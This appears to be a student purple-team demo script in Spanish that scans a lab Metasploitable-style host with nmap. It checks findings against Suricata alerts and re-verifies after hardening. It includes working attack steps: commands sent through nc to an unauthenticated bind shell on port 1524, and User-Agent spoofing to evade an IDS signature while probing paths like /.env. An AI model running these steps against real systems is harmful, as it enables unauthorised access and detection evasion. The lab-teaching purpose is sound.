#!/bin/bash
# =====================================================================
#  Asistente de Demo Coreografiada — Defensa TP3 Purple Team (Grupo 5)
#  Uso dentro de fc-atacante:
#    demo.sh capture-pre      -> Genera todas las evidencias -oA iniciales
#    demo.sh act1-blindspot   -> Punto 11/12: 1524 sin logs locales vs Suricata
#    demo.sh act2-nse         -> Punto 2/8/9: Script NSE propio en Lua
#    demo.sh act3-evasion     -> Punto 12: Firma UA -> Evasion -> Comportamental
#    demo.sh capture-post     -> Punto 15: Re-escaneo verificacion post-hardening
#    demo.sh alerts           -> Muestra ultimas alertas de Suricata en consola
# =====================================================================

set -u

TARGET="10.10.10.20"
PORTS="21,22,23,25,53,80,111,139,445,512,513,514,1099,1524,2049,2121,3306,5432,5900,6000,6667,8009,8180"

C_CYAN="\e[1;36m"
C_RED="\e[1;31m"
C_GREEN="\e[1;32m"
C_YELLOW="\e[1;33m"
C_RESET="\e[0m"

banner() {
  echo -e "\n${C_CYAN}================================================================${C_RESET}"
  echo -e "${C_CYAN}  $1${C_RESET}"
  echo -e "${C_CYAN}================================================================${C_RESET}"
}

show_recent_alerts() {
  local count="${1:-8}"
  if [ -f /suricata-logs/fast.log ]; then
    echo -e "\n${C_YELLOW}>>> Ultimas alertas capturadas por Suricata IDS (fast.log):${C_RESET}"
    tail -n "$count" /suricata-logs/fast.log
  else
    echo -e "${C_RED}[!] No se encontro /suricata-logs/fast.log${C_RESET}"
  fi
}

cmd_capture_pre() {
  mkdir -p /evidencias/pre
  banner "CAPTURA INICIAL (PRE-HARDENING) contra $TARGET"

  echo -e "${C_YELLOW}[1/6] Punto 1: Deteccion de versiones (-sV)...${C_RESET}"
  nmap -Pn -sT -sV -p "$PORTS" --max-rate 1500 -oA /evidencias/pre/p1_versiones "$TARGET"

  echo -e "\n${C_YELLOW}[2/6] Punto 3: Scripts 'vuln and safe' (--script-timeout 25s)...${C_RESET}"
  nmap -Pn -sT -sV -p "$PORTS" --script "vuln and safe and not ingreslock-root-check" --script-timeout 25s --max-rate 1500 -oA /evidencias/pre/p3_vuln_safe "$TARGET"

  echo -e "\n${C_YELLOW}[3/6] Punto 4: Correlacion de versiones con vulners (mincvss=7.0)...${C_RESET}"
  nmap -Pn -sT -sV -p "$PORTS" --script vulners --script-args vulners.mincvss=7.0 --script-timeout 30s --max-rate 1500 -oA /evidencias/pre/p4_vulners "$TARGET"

  echo -e "\n${C_YELLOW}[4/6] Punto 5: Verificacion activa CVE-2012-1823 (php-cgi)...${C_RESET}"
  nmap -Pn -sV -p 80 --script http-vuln-cve2012-1823 --max-rate 1500 -oA /evidencias/pre/p5_phpcgi "$TARGET"

  echo -e "\n${C_YELLOW}[5/6] Punto 6: Malas configuraciones (ftp-anon, mysql-empty-password, http-trace)...${C_RESET}"
  nmap -Pn -sV -p 21,80,3306 --script ftp-anon,mysql-empty-password,http-trace --max-rate 1500 -oA /evidencias/pre/p6_misconfig "$TARGET"

  echo -e "\n${C_YELLOW}[6/6] Punto 8/9: Script NSE propio (ingreslock-root-check)...${C_RESET}"
  nmap -Pn -sV -p 1524 --script ingreslock-root-check --max-rate 1500 -oA /evidencias/pre/p8_custom_nse "$TARGET"

  echo -e "\n${C_GREEN}[OK] Evidencias PRE guardadas en /evidencias/pre/${C_RESET}"
  ls -lh /evidencias/pre/*.xml
}

cmd_act1_blindspot() {
  banner "ACTO 1 · EL PUNTO CIEGO (Punto 11 + Regla P12-a)"
  echo -e "${C_YELLOW}1) Conexion directa al puerto 1524 sin usuario ni contrasena (solo lectura):${C_RESET}"
  printf 'id; hostname; echo "--- last -n 5 (wtmp) ---"; last -n 5; echo "--- grep 10.10.10.10 en /var/log/auth.log ---"; grep -c "10.10.10.10" /var/log/auth.log 2>/dev/null || echo "0 coincidencias"; exit\n' \
    | nc -w 4 "$TARGET" 1524

  echo -e "\n${C_YELLOW}2) Contraste: intento de login FTP anonimo (usa vsftpd/PAM -> si deja log y dispara control P15):${C_RESET}"
  printf 'USER anonymous\r\nPASS \r\nPWD\r\nQUIT\r\n' | nc -w 4 "$TARGET" 21

  sleep 1
  show_recent_alerts 6
}

cmd_act2_nse() {
  banner "ACTO 2 · SCRIPT NSE PROPIO EN LUA (Puntos 2, 8 y 9)"
  echo -e "${C_YELLOW}Ejecutando: nmap -Pn -p 1524 --script ingreslock-root-check $TARGET${C_RESET}\n"
  nmap -Pn -p 1524 --script ingreslock-root-check "$TARGET"
  sleep 1
  show_recent_alerts 4
}

cmd_act3_evasion() {
  banner "ACTO 3 · FIRMA vs EVASION vs DETECCION COMPORTAMENTAL (Punto 12)"

  echo -e "${C_YELLOW}[Paso 3A] Escaneo HTTP NSE normal (User-Agent por defecto de Nmap):${C_RESET}"
  echo -e "Comando: nmap -Pn -p 80 --script http-title $TARGET"
  nmap -Pn -p 80 --script http-title "$TARGET"
  sleep 1
  echo -e "${C_GREEN}-> Resultado esperado: dispara sid:1000002 (Firma User-Agent NSE).${C_RESET}"
  show_recent_alerts 3

  echo -e "\n${C_YELLOW}[Paso 3B] EVASION: cambiamos User-Agent a Chrome y sondeamos rutas inexistentes:${C_RESET}"
  echo -e 'Comando: nmap -Pn -p 80 --script http-enum --script-args "http.useragent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" --host-timeout 6s 10.10.10.20'
  # Sondeo rapido con Nmap usando UA de Chrome + rutas comunes que devuelven 404
  nmap -Pn -p 80 --script http-title,http-git,http-svn-info,http-robots.txt,http-vuln-cve2012-1823 \
    --script-args 'http.useragent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36' \
    "$TARGET" >/dev/null 2>&1 || true

  # Complementamos con rafaga corta simulando enumeracion de paths con el mismo UA suplantado
  for path in /sdk /HNAP1 /evox/about /admin-panel-g5 /backup.zip /config.old /.env /wp-login.php; do
    curl -s -o /dev/null -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36" "http://${TARGET}${path}" || true
  done

  sleep 1
  echo -e "${C_GREEN}-> Resultado esperado: sid:1000002 NO dispara (bypass exitoso), PERO salta sid:1000003 (comportamental 404)!${C_RESET}"
  show_recent_alerts 5
}

cmd_capture_post() {
  mkdir -p /evidencias/post
  banner "RE-ESCANEO DE VERIFICACION (POST-HARDENING · Punto 15)"

  echo -e "${C_YELLOW}[1/3] Superficie de puertos post-hardening...${C_RESET}"
  nmap -Pn -sT -sV -p "$PORTS" --max-rate 1500 -oA /evidencias/post/post_versiones "$TARGET"

  echo -e "\n${C_YELLOW}[2/3] Verificacion de controles criticos (1524, FTP anon, MySQL root, HTTP TRACE)...${C_RESET}"
  nmap -Pn -sT -sV -p 21,80,1524,3306 --script ingreslock-root-check,ftp-anon,mysql-empty-password,http-trace --max-rate 1500 -oA /evidencias/post/post_misconfig "$TARGET"

  echo -e "\n${C_YELLOW}[3/3] Re-escaneo SSL/TLS (SMTP 25 y PostgreSQL 5432)...${C_RESET}"
  nmap -Pn -sT -sV -p 25,5432 --script "ssl-poodle,ssl-dh-params,ssl-ccs-injection" --max-rate 1500 -oA /evidencias/post/post_tls "$TARGET"

  echo -e "\n${C_GREEN}[OK] Evidencias POST guardadas en /evidencias/post/${C_RESET}"
  ls -lh /evidencias/post/*.xml
}

case "${1:-help}" in
  capture-pre)    cmd_capture_pre ;;
  act1-blindspot) cmd_act1_blindspot ;;
  act2-nse)       cmd_act2_nse ;;
  act3-evasion)   cmd_act3_evasion ;;
  capture-post)   cmd_capture_post ;;
  alerts)         show_recent_alerts "${2:-12}" ;;
  *)
    echo "Uso: demo.sh <subcomando>"
    echo "  capture-pre      Genera evidencias -oA iniciales (Puntos 1, 3, 4, 5, 6, 8)"
    echo "  act1-blindspot   Acto 1: Bindshell 1524 (0 logs locales) vs Suricata sid:1000001"
    echo "  act2-nse         Acto 2: Ejecuta nuestro script NSE propio (ingreslock-root-check)"
    echo "  act3-evasion     Acto 3: Firma UA (sid:1000002) -> Evasion -> Comportamental (sid:1000003)"
    echo "  capture-post     Punto 15: Re-escaneo de verificacion post-hardening"
    echo "  alerts [N]       Muestra las ultimas N alertas de Suricata"
    ;;
esac
